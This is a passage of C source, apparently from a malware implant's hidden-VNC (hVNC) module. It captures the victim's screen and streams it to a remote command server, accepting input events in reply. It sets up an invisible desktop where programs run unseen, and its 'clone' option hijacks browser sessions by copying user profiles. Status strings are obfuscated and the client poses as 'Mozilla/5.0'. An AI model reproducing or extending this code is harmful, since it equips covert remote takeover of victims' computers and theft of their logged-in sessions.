                                ShowWindow(hw, SW_SHOWMAXIMIZED);
                            }
                        }
                    }
                    hw = GetWindow(hw, GW_HWNDNEXT);
                }
            }
        }

        /* If main thread hasn't finished sending, just process input */
        if (wait != WAIT_OBJECT_0) continue;

        /* ── Capture + encode ─────────────────────────────────────── */
        DWORD cap_start = GetTickCount();

        ctx->result = capture_raw_pixels(ctx->vnc, &ctx->grid);
        if (ctx->result != 0) {
            SetEvent(ctx->frame_sent_evt); /* allow next iteration */
            Sleep(5);
            continue;
        }

        int dirty = encode_frame_tiled(&ctx->grid, ctx->vnc->quality, &ctx->jpeg);
        if (dirty < 0) {
            SetEvent(ctx->frame_sent_evt);
            Sleep(5);
            continue;
        }

        /* Skip when idle: 0 dirty tiles + no input for 200ms → backoff */
        if (dirty == 0 && (GetTickCount() - ctx->vnc->last_input_tick) > 200) {
            SetEvent(ctx->frame_sent_evt);
            Sleep(hvnc_idle_backoff);
            /* Progressive backoff: 20→40→80→100ms cap */
            if (hvnc_idle_backoff < 100) {
                hvnc_idle_backoff *= 2;
                if (hvnc_idle_backoff > 100) hvnc_idle_backoff = 100;
            }
            continue;
        }
        hvnc_idle_backoff = 20; /* Reset on dirty frame */

        /* FPS limiting in capture thread — avoids capturing frames that
           will be dropped, saving CPU compared to limiting in send thread */
        {
            int eff_fps = ctx->vnc->target_fps > 0 ? ctx->vnc->target_fps : 20;
            DWORD cap_elapsed = GetTickCount() - cap_start;
            DWORD cap_target = 1000 / (DWORD)eff_fps;
            if (cap_elapsed < cap_target)
                Sleep(cap_target - cap_elapsed);
        }

        /* ── Swap into pipeline buffer ────────────────────────────── */
        EnterCriticalSection(&ctx->pipe_lock);
        /* Zero-copy swap */
        uint8_t *tmp_data = ctx->pipe_buf.data;
        size_t   tmp_cap  = ctx->pipe_buf.cap;
        ctx->pipe_buf.data = ctx->jpeg.data;
        ctx->pipe_buf.cap  = ctx->jpeg.cap;
        ctx->pipe_buf.len  = ctx->jpeg.len;
        ctx->pipe_width  = ctx->grid.width;
        ctx->pipe_height = ctx->grid.height;
        ctx->jpeg.data = tmp_data;
        ctx->jpeg.cap  = tmp_cap;
        ctx->jpeg.len  = 0;
        LeaveCriticalSection(&ctx->pipe_lock);

        SetEvent(ctx->frame_ready_evt);
    }

    if (ctx->jpeg.data) { free(ctx->jpeg.data); ctx->jpeg.data = NULL; }
    if (ctx->pipe_buf.data) { free(ctx->pipe_buf.data); ctx->pipe_buf.data = NULL; }
    tile_grid_free(&ctx->grid);
    VNC_LOG("[hVNC-cap] Capture thread exiting\n");
    return 0;
}

/* ── VNC thread ───────────────────────────────────────────────────── */

static DWORD WINAPI vnc_thread_proc(LPVOID param) {
    vnc_state_t *vnc = (vnc_state_t *)param;
    jpeg_buffer_t jpeg = {0};
    tile_grid_t tile_grid;
    tile_grid_init(&tile_grid);
    tile_grid.tile_size = TILE_SIZE; /* 128px for regular VNC */

    VNC_LOG("[%s] Thread started (token=%.8s..., fps=%d, quality=%d)\n",
            vnc->is_hvnc ? "hVNC" : "VNC",
            vnc->token, vnc->target_fps, vnc->quality);

    /* hVNC: launch a SEPARATE capture thread on the hidden desktop. */
    hvnc_capture_ctx_t cap_ctx;
    HANDLE cap_thread = NULL;
    memset(&cap_ctx, 0, sizeof(cap_ctx));
    cap_ctx.grid.tile_size = HVNC_TILE_SIZE; /* 64px for hVNC */
    cap_ctx.grid.tj_compressor = tjInitCompress();

    /* Pipeline for regular VNC (double-buffer) */
    vnc_pipeline_t pipeline;
    HANDLE pipeline_thread = NULL;
    memset(&pipeline, 0, sizeof(pipeline));

    if (vnc->is_hvnc && vnc->hidden_desktop) {
        cap_ctx.desktop = vnc->hidden_desktop;
        cap_ctx.vnc = vnc;
        cap_ctx.frame_ready_evt = CreateEvent(NULL, FALSE, FALSE, NULL);
        cap_ctx.frame_sent_evt  = CreateEvent(NULL, FALSE, TRUE, NULL); /* initially signaled */
        InitializeCriticalSection(&cap_ctx.pipe_lock);
        InitializeCriticalSection(&cap_ctx.input_lock);
        if (!cap_ctx.frame_ready_evt || !cap_ctx.frame_sent_evt) {
            VNC_LOG("[hVNC] Failed to create pipeline events\n");
            if (cap_ctx.frame_ready_evt) CloseHandle(cap_ctx.frame_ready_evt);
            if (cap_ctx.frame_sent_evt) CloseHandle(cap_ctx.frame_sent_evt);
            DeleteCriticalSection(&cap_ctx.pipe_lock);
            DeleteCriticalSection(&cap_ctx.input_lock);
            InterlockedExchange(&vnc->running, 0);
            return 1;
        }
        InterlockedExchange(&cap_ctx.alive, 1);
        cap_thread = CreateThread(NULL, 0, hvnc_capture_thread, &cap_ctx, 0, NULL);
        if (!cap_thread) {
            VNC_LOG("[hVNC] Failed to create capture thread: %lu\n", GetLastError());
            CloseHandle(cap_ctx.frame_ready_evt);
            CloseHandle(cap_ctx.frame_sent_evt);
            DeleteCriticalSection(&cap_ctx.pipe_lock);
            DeleteCriticalSection(&cap_ctx.input_lock);
            InterlockedExchange(&vnc->running, 0);
            return 1;
        }
        VNC_LOG("[hVNC] Pipeline capture thread started, main thread stays on default desktop\n");
    }

    /* Init own WinHTTP session (on the default desktop — always works) */
    wchar_t ua_wide[256];
    to_wide(vnc->user_agent, ua_wide, 256);

    vnc->session = WinHttpOpen(ua_wide,
                                WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                WINHTTP_NO_PROXY_NAME,
                                WINHTTP_NO_PROXY_BYPASS, 0);
    if (!vnc->session) {
        VNC_LOG("[VNC] WinHttpOpen failed: %lu\n", GetLastError());
        goto thread_exit;
    }

    vnc->connect = WinHttpConnect(vnc->session, vnc->host, vnc->port, 0);
    if (!vnc->connect) {
        VNC_LOG("[VNC] WinHttpConnect failed: %lu\n", GetLastError());
        WinHttpCloseHandle(vnc->session);
        vnc->session = NULL;
        goto thread_exit;
    }

    /* Attempt WebSocket connection */
    vnc->use_websocket = FALSE;
    InitializeCriticalSection(&vnc->ws_input_lock);
    vnc->ws_input_evt = CreateEvent(NULL, FALSE, FALSE, NULL);

    if (vnc_ws_connect(vnc)) {
        vnc->use_websocket = TRUE;
        /* Start WebSocket receive thread */
        vnc->ws_recv_thread = CreateThread(NULL, 0, vnc_ws_recv_thread, vnc, 0, NULL);
        if (!vnc->ws_recv_thread) {
            VNC_LOG("[WS] Failed to create recv thread, falling back to HTTP\n");
            vnc_ws_close(vnc);
            vnc->use_websocket = FALSE;
        } else {
            VNC_LOG("[VNC] Using WebSocket transport\n");
        }
    } else {
        VNC_LOG("[VNC] WebSocket upgrade failed, using HTTP POST fallback\n");
    }

    /* Start pipeline capture thread for regular VNC */
    if (!vnc->is_hvnc) {
        InitializeCriticalSection(&pipeline.lock);
        pipeline.frame_ready_evt = CreateEvent(NULL, FALSE, FALSE, NULL);
        pipeline.frame_sent_evt  = CreateEvent(NULL, FALSE, TRUE, NULL); /* initially signaled */
        InterlockedExchange(&pipeline.alive, 1);

        void **cap_args = (void **)malloc(3 * sizeof(void *));
        if (cap_args && pipeline.frame_ready_evt && pipeline.frame_sent_evt) {
            cap_args[0] = vnc;
            cap_args[1] = &tile_grid;
            cap_args[2] = &pipeline;
            pipeline_thread = CreateThread(NULL, 0, vnc_capture_thread, cap_args, 0, NULL);
            if (!pipeline_thread) {
                VNC_LOG("[VNC] Failed to create pipeline capture thread\n");
                free(cap_args);
                InterlockedExchange(&pipeline.alive, 0);
            } else {
                VNC_LOG("[VNC] Pipeline capture thread started\n");
            }
        } else {
            free(cap_args);
        }
    }

    VNC_LOG("[%s] Starting capture loop -> %ls:%d (tls=%d, ws=%d)\n",
            vnc->is_hvnc ? "hVNC" : "VNC",
            vnc->host, (int)vnc->port, (int)vnc->use_tls,
            (int)vnc->use_websocket);

    /* Main network loop */
    int consecutive_capture_fails = 0;
    int consecutive_post_fails = 0;
    BOOL ws_reconnect_tried = FALSE;
    DWORD fallback_idle_backoff = 20; /* idle backoff for inline fallback path */

    while (InterlockedCompareExchange(&vnc->running, 1, 1)) {
        DWORD frame_start = GetTickCount();
        int width = 0, height = 0;
        jpeg_buffer_t *frame_jpeg;

        /* ── Get the next frame ─────────────────────────────────────── */
        if (cap_thread) {
            /* hVNC pipeline: wait for capture thread to produce a frame */
            if (!InterlockedCompareExchange(&cap_ctx.alive, 1, 1)) {
                VNC_LOG("[hVNC] Capture thread died, stopping\n");
                break;
            }
            DWORD wait = WaitForSingleObject(cap_ctx.frame_ready_evt, 500);
            if (!InterlockedCompareExchange(&vnc->running, 1, 1)) break;
            if (wait == WAIT_TIMEOUT) continue;

            /* Grab frame from pipeline buffer */
            EnterCriticalSection(&cap_ctx.pipe_lock);
            if (cap_ctx.pipe_buf.len == 0) {
                LeaveCriticalSection(&cap_ctx.pipe_lock);
                SetEvent(cap_ctx.frame_sent_evt);
                continue;
            }
            /* Swap into local jpeg */
            uint8_t *tmp_data = jpeg.data;
            size_t   tmp_cap  = jpeg.cap;
            jpeg.data = cap_ctx.pipe_buf.data;
            jpeg.cap  = cap_ctx.pipe_buf.cap;
            jpeg.len  = cap_ctx.pipe_buf.len;
            cap_ctx.pipe_buf.data = tmp_data;
            cap_ctx.pipe_buf.cap  = tmp_cap;
            cap_ctx.pipe_buf.len  = 0;
            width  = cap_ctx.pipe_width;
            height = cap_ctx.pipe_height;
            LeaveCriticalSection(&cap_ctx.pipe_lock);

            frame_jpeg = &jpeg;
        } else if (pipeline_thread) {
            /* Regular VNC with pipeline: wait for capture thread to produce frame */
            DWORD wait = WaitForSingleObject(pipeline.frame_ready_evt, 500);
            if (!InterlockedCompareExchange(&vnc->running, 1, 1)) break;
            if (wait == WAIT_TIMEOUT) continue;

            EnterCriticalSection(&pipeline.lock);
            /* Use pipeline buffer directly */
            if (pipeline.frame_buf.len == 0) {
                LeaveCriticalSection(&pipeline.lock);
                SetEvent(pipeline.frame_sent_evt);
                continue;
            }
            /* Swap into local jpeg for sending */
            uint8_t *tmp_data = jpeg.data;
            size_t   tmp_cap  = jpeg.cap;
            jpeg.data = pipeline.frame_buf.data;
            jpeg.cap  = pipeline.frame_buf.cap;
            jpeg.len  = pipeline.frame_buf.len;
            pipeline.frame_buf.data = tmp_data;
            pipeline.frame_buf.cap  = tmp_cap;
            pipeline.frame_buf.len  = 0;
            width = pipeline.width;
            height = pipeline.height;
            LeaveCriticalSection(&pipeline.lock);

            frame_jpeg = &jpeg;
        } else {
            /* Regular VNC without pipeline (fallback) */
            /* Respect capture_method: 0=auto, 1=DXGI only, 2=GDI only.
             * hVNC always uses GDI since DXGI doesn't work on hidden desktops. */
            int use_gdi = (vnc->is_hvnc || vnc->capture_method == 2);
            int use_dxgi = (!use_gdi && vnc->capture_method != 2);

            if (use_dxgi) {
                int dxgi_rc = capture_raw_pixels_dxgi(vnc, &tile_grid);
                if (dxgi_rc == 1) {
                    /* No change — skip */
                    Sleep(5);
                    continue;
                }
                if (dxgi_rc != 0) {
                    tile_grid.bgra_ptr = NULL; /* DXGI failed, fallback to GDI */
                    use_gdi = (vnc->capture_method != 1); /* Don't fallback if DXGI-only */
                }
            }

            if (use_gdi && tile_grid.bgra_ptr == NULL) {
                if (capture_raw_pixels(vnc, &tile_grid) != 0) {
                    consecutive_capture_fails++;
                    if (consecutive_capture_fails <= 3 || (consecutive_capture_fails % 100) == 0)
                        VNC_LOG("[VNC] Frame capture failed (attempt %d)\n", consecutive_capture_fails);
                    Sleep(5);
                    continue;
                }
            }
            int fb_dirty = encode_frame_tiled(&tile_grid, vnc->quality, &jpeg);
            if (fb_dirty < 0) {
                if (tile_grid.bgra_ptr) {
                    dxgi_release_frame(g_dxgi_ctx);
                    tile_grid.bgra_ptr = NULL;
                }
                Sleep(5);
                continue;
            }
            /* Release DXGI mapped frame after encoding */
            if (tile_grid.bgra_ptr) {
                dxgi_release_frame(g_dxgi_ctx);
                tile_grid.bgra_ptr = NULL;
            }
            /* Idle frame skip for inline fallback path */
            if (fb_dirty == 0 && (GetTickCount() - vnc->last_input_tick) > 200) {
                Sleep(fallback_idle_backoff);
                if (fallback_idle_backoff < 100) {
                    fallback_idle_backoff *= 2;
                    if (fallback_idle_backoff > 100) fallback_idle_backoff = 100;
                }
                continue;
            }
            fallback_idle_backoff = 20;
            /* Adaptive tile sizing for inline fallback path */
            if (!vnc->is_hvnc)
                adaptive_tile_resize(&tile_grid);
            width = tile_grid.width;
            height = tile_grid.height;
            frame_jpeg = &jpeg;
        }
        consecutive_capture_fails = 0;

        /* ── Send frame ─────────────────────────────────────────────── */
        if (vnc->use_websocket && InterlockedCompareExchange(&vnc->ws_connected, 1, 1)) {
            /* WebSocket path — fast, non-blocking send */
            int ws_rc = vnc_ws_send_frame(vnc, frame_jpeg);

            if (ws_rc != 0) {
                /* WebSocket send failed */
                if (!ws_reconnect_tried) {
                    ws_reconnect_tried = TRUE;
                    if (vnc_ws_reconnect(vnc)) {
                        VNC_LOG("[WS] Reconnected, retrying send\n");
                        vnc_ws_send_frame(vnc, frame_jpeg); /* best effort */
                    } else {
                        VNC_LOG("[WS] Reconnect failed, falling back to HTTP POST\n");
                        vnc->use_websocket = FALSE;
                    }
                } else {
                    VNC_LOG("[WS] Send failed after reconnect, falling back to HTTP POST\n");
                    vnc->use_websocket = FALSE;
                }
            }

            /* Check for input from WS receive thread */
            if (WaitForSingleObject(vnc->ws_input_evt, 0) == WAIT_OBJECT_0) {
                EnterCriticalSection(&vnc->ws_input_lock);
                if (vnc->ws_input_data && vnc->ws_input_len > 0) {
                    if (cap_thread) {
                        EnterCriticalSection(&cap_ctx.input_lock);
                        free(cap_ctx.input_data);
                        cap_ctx.input_data = vnc->ws_input_data;
                        cap_ctx.input_len = vnc->ws_input_len;
                        LeaveCriticalSection(&cap_ctx.input_lock);
                        vnc->ws_input_data = NULL;
                    } else {
                        process_input_events(vnc, vnc->ws_input_data, vnc->ws_input_len);
                        free(vnc->ws_input_data);
                        vnc->ws_input_data = NULL;
                    }
                    vnc->ws_input_len = 0;
                }
                LeaveCriticalSection(&vnc->ws_input_lock);
            }
        } else {
            /* HTTP POST fallback path */
            uint32_t token_len = (uint32_t)strlen(vnc->token);
            size_t body_len = 4 + token_len + 8 + frame_jpeg->len;
            uint8_t *body = (uint8_t *)malloc(body_len);
            if (!body) {
                if (cap_thread) SetEvent(cap_ctx.frame_sent_evt);
                if (pipeline_thread) SetEvent(pipeline.frame_sent_evt);
                Sleep(100);
                continue;
            }

            size_t off = 0;
            body[off++] = (uint8_t)(token_len);
            body[off++] = (uint8_t)(token_len >> 8);
            body[off++] = (uint8_t)(token_len >> 16);
            body[off++] = (uint8_t)(token_len >> 24);
            memcpy(body + off, vnc->token, token_len);
            off += token_len;
            uint64_t fn_val = vnc->frame_number++;
            body[off++] = (uint8_t)(fn_val);
            body[off++] = (uint8_t)(fn_val >> 8);
            body[off++] = (uint8_t)(fn_val >> 16);
            body[off++] = (uint8_t)(fn_val >> 24);
            body[off++] = (uint8_t)(fn_val >> 32);
            body[off++] = (uint8_t)(fn_val >> 40);
            body[off++] = (uint8_t)(fn_val >> 48);
            body[off++] = (uint8_t)(fn_val >> 56);
            memcpy(body + off, frame_jpeg->data, frame_jpeg->len);

            uint8_t *resp = NULL;
            size_t resp_len = 0;
            int rc = vnc_post_frame(vnc, body, body_len, &resp, &resp_len);
            free(body);

            if (rc == 1) {
                VNC_LOG("[%s] Server returned 410, stopping\n",
                        vnc->is_hvnc ? "hVNC" : "VNC");
                if (resp) free(resp);
                InterlockedExchange(&vnc->running, 0);
                if (cap_thread) SetEvent(cap_ctx.frame_sent_evt);
                if (pipeline_thread) SetEvent(pipeline.frame_sent_evt);
                break;
            }

            if (rc == -1) {
                consecutive_post_fails++;
                if (consecutive_post_fails <= 3 || (consecutive_post_fails % 100) == 0)
                    VNC_LOG("[%s] Frame POST failed (attempt %d)\n",
                            vnc->is_hvnc ? "hVNC" : "VNC", consecutive_post_fails);
            } else {
                if (consecutive_post_fails > 0)
                    VNC_LOG("[%s] Frame POST recovered after %d failures\n",
                            vnc->is_hvnc ? "hVNC" : "VNC", consecutive_post_fails);
                consecutive_post_fails = 0;
            }

            if (rc == 0 && resp && resp_len > 0) {
                if (cap_thread) {
                    EnterCriticalSection(&cap_ctx.input_lock);
                    free(cap_ctx.input_data);
                    cap_ctx.input_data = resp;
                    cap_ctx.input_len = resp_len;
                    LeaveCriticalSection(&cap_ctx.input_lock);
                    resp = NULL;
                } else {
                    process_input_events(vnc, resp, resp_len);
                }
            }
            if (resp) free(resp);
        }

        /* Signal pipeline that send is done */
        if (cap_thread) SetEvent(cap_ctx.frame_sent_evt);
        if (pipeline_thread) SetEvent(pipeline.frame_sent_evt);

        /* Frame rate limiting — only for non-hVNC (regular VNC / pipeline).
           hVNC FPS limiting is done in the capture thread to avoid
           capturing frames that will be dropped. */
        if (!cap_thread) {
            int effective_fps = vnc->target_fps > 0 ? vnc->target_fps : 20;
            DWORD elapsed = GetTickCount() - frame_start;
            DWORD target_interval = 1000 / (DWORD)effective_fps;
            if (elapsed < target_interval) {
                Sleep(target_interval - elapsed);
            }
        }
    }

thread_exit:
    /* Stop pipeline capture thread */
    if (pipeline_thread) {
        InterlockedExchange(&pipeline.alive, 0);
        SetEvent(pipeline.frame_sent_evt); /* wake it so it exits */
        WaitForSingleObject(pipeline_thread, 3000);
        CloseHandle(pipeline_thread);
        CloseHandle(pipeline.frame_ready_evt);
        CloseHandle(pipeline.frame_sent_evt);
        free(pipeline.frame_buf.data);
        DeleteCriticalSection(&pipeline.lock);
    }

    /* Close WebSocket */
    if (vnc->use_websocket || vnc->ws_handle) {
        vnc_ws_close(vnc);
    }
    if (vnc->ws_input_evt) { CloseHandle(vnc->ws_input_evt); vnc->ws_input_evt = NULL; }
    free(vnc->ws_input_data); vnc->ws_input_data = NULL;
    free(vnc->ws_send_buf); vnc->ws_send_buf = NULL; vnc->ws_send_cap = 0;
    DeleteCriticalSection(&vnc->ws_input_lock);

    /* Stop hVNC pipeline capture thread */
    if (cap_thread) {
        InterlockedExchange(&cap_ctx.alive, 0);
        SetEvent(cap_ctx.frame_sent_evt); /* wake it so it exits */
        WaitForSingleObject(cap_thread, 3000);
        CloseHandle(cap_thread);
        CloseHandle(cap_ctx.frame_ready_evt);
        CloseHandle(cap_ctx.frame_sent_evt);
        free(cap_ctx.input_data);
        free(cap_ctx.pipe_buf.data);
        DeleteCriticalSection(&cap_ctx.pipe_lock);
        DeleteCriticalSection(&cap_ctx.input_lock);
    }

    /* Cleanup */
    if (jpeg.data) free(jpeg.data);
    tile_grid_free(&tile_grid);
    if (vnc->connect) { WinHttpCloseHandle(vnc->connect); vnc->connect = NULL; }
    if (vnc->session) { WinHttpCloseHandle(vnc->session); vnc->session = NULL; }

    InterlockedExchange(&vnc->running, 0);

    VNC_LOG("[%s] Thread exiting (posted %llu frames)\n",
            vnc->is_hvnc ? "hVNC" : "VNC",
            (unsigned long long)vnc->frame_number);
    return 0;
}

/* ── Shared stop helper ───────────────────────────────────────────── */

static void stop_existing_session(void) {
    if (g_vnc && InterlockedCompareExchange(&g_vnc->running, 1, 1)) {
        InterlockedExchange(&g_vnc->running, 0);
        if (g_vnc_thread) {
            WaitForSingleObject(g_vnc_thread, 5000);
            CloseHandle(g_vnc_thread);
            g_vnc_thread = NULL;
        }
        if (g_vnc->is_hvnc) {
            hvnc_cleanup(g_vnc);
        }
        free(g_vnc);
        g_vnc = NULL;
    }
    /* Clean up DXGI context */
    if (g_dxgi_ctx) {
        dxgi_cleanup(g_dxgi_ctx);
        g_dxgi_ctx = NULL;
    }
}

/* ── Command handlers ─────────────────────────────────────────────── */

int cmd_vnc_start(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    if (task->num_args < 2) {
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("bad args: [token, server_url]");
        return -1;
    }

    /* Stop existing session if any (VNC or hVNC) */
    stop_existing_session();

    vnc_state_t *vnc = (vnc_state_t *)calloc(1, sizeof(vnc_state_t));
    if (!vnc) {
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("ERR 701: alloc");
        return -1;
    }

    strncpy(vnc->token, task->args[0], sizeof(vnc->token) - 1);
    vnc->token[sizeof(vnc->token) - 1] = '\0';
    strncpy(vnc->server_url, task->args[1], sizeof(vnc->server_url) - 1);
    vnc->server_url[sizeof(vnc->server_url) - 1] = '\0';
    strncpy(vnc->user_agent, "Mozilla/5.0", sizeof(vnc->user_agent) - 1);
    vnc->user_agent[sizeof(vnc->user_agent) - 1] = '\0';
    vnc->quality = 35;
    vnc->target_fps = 20;
    vnc->frame_number = 0;
    vnc->is_hvnc = FALSE;

    /* Parse URL to get host/port/tls */
    if (vnc_parse_url(vnc->server_url, vnc->host, 512, &vnc->port, &vnc->use_tls) != 0) {
        free(vnc);
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("ERR 702: url parse");
        return -1;
    }

    /* Init DXGI Desktop Duplication (regular VNC only, not hVNC).
     * Silent fallback to GDI if DXGI is unavailable. */
    if (!g_dxgi_ctx) {
        g_dxgi_ctx = dxgi_init();
        g_dxgi_reinit_tried = 0; /* reset for new session */
        if (g_dxgi_ctx) {
            VNC_LOG("[VNC] DXGI Desktop Duplication initialized\n");
        } else {
            VNC_LOG("[VNC] DXGI unavailable, using GDI capture\n");
        }
    }

    InterlockedExchange(&vnc->running, 1);
    InterlockedExchangePointer((volatile PVOID *)&g_vnc, vnc);

    HANDLE thread = CreateThread(NULL, 0, vnc_thread_proc, vnc, 0, NULL);
    if (!thread) {
        DWORD err = GetLastError();
        InterlockedExchangePointer((volatile PVOID *)&g_vnc, NULL);
        free(vnc);
        result->success = false;
        result->error_code = (int32_t)err;
        result->error_message = _strdup("ERR 703: thread create");
        return -1;
    }
    InterlockedExchangePointer((volatile PVOID *)&g_vnc_thread, thread);

    result->success = true;
    result->output = _strdup("streaming started");
    return 0;
}

int cmd_vnc_stop(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    if (!g_vnc || !InterlockedCompareExchange(&g_vnc->running, 1, 1)) {
        result->success = true;
        result->output = _strdup("not running");
        return 0;
    }

    stop_existing_session();

    result->success = true;
    result->output = _strdup("streaming stopped");
    return 0;
}

/* ── hVNC command handlers ────────────────────────────────────────── */

int cmd_hvnc_start(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    if (task->num_args < 2) {
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("bad args: [token, server_url]");
        return -1;
    }

    /* Stop existing session if any (VNC or hVNC) */
    stop_existing_session();

    vnc_state_t *vnc = (vnc_state_t *)calloc(1, sizeof(vnc_state_t));
    if (!vnc) {
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("ERR 801: alloc");
        return -1;
    }

    strncpy(vnc->token, task->args[0], sizeof(vnc->token) - 1);
    vnc->token[sizeof(vnc->token) - 1] = '\0';
    strncpy(vnc->server_url, task->args[1], sizeof(vnc->server_url) - 1);
    vnc->server_url[sizeof(vnc->server_url) - 1] = '\0';
    strncpy(vnc->user_agent, "Mozilla/5.0", sizeof(vnc->user_agent) - 1);
    vnc->user_agent[sizeof(vnc->user_agent) - 1] = '\0';
    vnc->quality = 35;
    vnc->target_fps = 20;
    vnc->frame_number = 0;
    vnc->is_hvnc = TRUE;

    /* Create hidden desktop */
    if (hvnc_create_desktop(vnc) != 0) {
        free(vnc);
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("Failed to create hidden desktop (insufficient privileges?)");
        return -1;
    }

    /* Auto-launch explorer.exe for shell/taskbar */
    hvnc_launch_process(vnc, "explorer.exe", 0);

    /* Give explorer time to initialize */
    Sleep(2000);

    /* Parse URL to get host/port/tls */
    if (vnc_parse_url(vnc->server_url, vnc->host, 512, &vnc->port, &vnc->use_tls) != 0) {
        hvnc_cleanup(vnc);
        free(vnc);
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("ERR 802: url parse");
        return -1;
    }

    InterlockedExchange(&vnc->running, 1);
    InterlockedExchangePointer((volatile PVOID *)&g_vnc, vnc);

    HANDLE thread = CreateThread(NULL, 0, vnc_thread_proc, vnc, 0, NULL);
    if (!thread) {
        DWORD err = GetLastError();
        InterlockedExchangePointer((volatile PVOID *)&g_vnc, NULL);
        hvnc_cleanup(vnc);
        free(vnc);
        result->success = false;
        result->error_code = (int32_t)err;
        result->error_message = _strdup("ERR 803: thread create");
        return -1;
    }
    InterlockedExchangePointer((volatile PVOID *)&g_vnc_thread, thread);

    {
        char msg_buf[64];
        obf_decrypt_to(OBF_HVNC_STARTED, msg_buf, sizeof(msg_buf));
        result->success = true;
        result->output = _strdup(msg_buf);
        obf_wipe(msg_buf, sizeof(msg_buf));
    }
    return 0;
}

int cmd_hvnc_stop(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    if (!g_vnc || !g_vnc->is_hvnc) {
        char msg_buf[64];
        obf_decrypt_to(OBF_HVNC_NOT_RUNNING, msg_buf, sizeof(msg_buf));
        result->success = true;
        result->output = _strdup(msg_buf);
        obf_wipe(msg_buf, sizeof(msg_buf));
        return 0;
    }

    stop_existing_session();

    {
        char msg_buf[64];
        obf_decrypt_to(OBF_HVNC_STOPPED, msg_buf, sizeof(msg_buf));
        result->success = true;
        result->output = _strdup(msg_buf);
        obf_wipe(msg_buf, sizeof(msg_buf));
    }
    return 0;
}

int cmd_hvnc_exec(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    if (task->num_args < 1) {
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("bad args: [command_line]");
        return -1;
    }

    if (!g_vnc || !g_vnc->is_hvnc || !g_vnc->hidden_desktop) {
        result->success = false;
        result->error_code = -1;
        {
            char msg_buf[64];
            obf_decrypt_to(OBF_HVNC_NOT_ACTIVE, msg_buf, sizeof(msg_buf));
            result->error_message = _strdup(msg_buf);
            obf_wipe(msg_buf, sizeof(msg_buf));
        }
        return -1;
    }

    /* Second arg "clone" enables session hijacking (profile cloning) */
    int clone_session = 0;
    if (task->num_args >= 2 && _stricmp(task->args[1], "clone") == 0) {
        clone_session = 1;
    }

    if (hvnc_launch_process(g_vnc, task->args[0], clone_session) != 0) {
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("Failed to launch process on hidden desktop");
        return -1;
    }

    char msg[512];
    snprintf(msg, sizeof(msg), "Launched on hidden desktop%s: %s",
             clone_session ? " (session hijack)" : "", task->args[0]);
    result->success = true;
    result->output = _strdup(msg);
    return 0;
}

void vnc_cleanup(void) {
    stop_existing_session();
}

#endif /* _WIN32 */
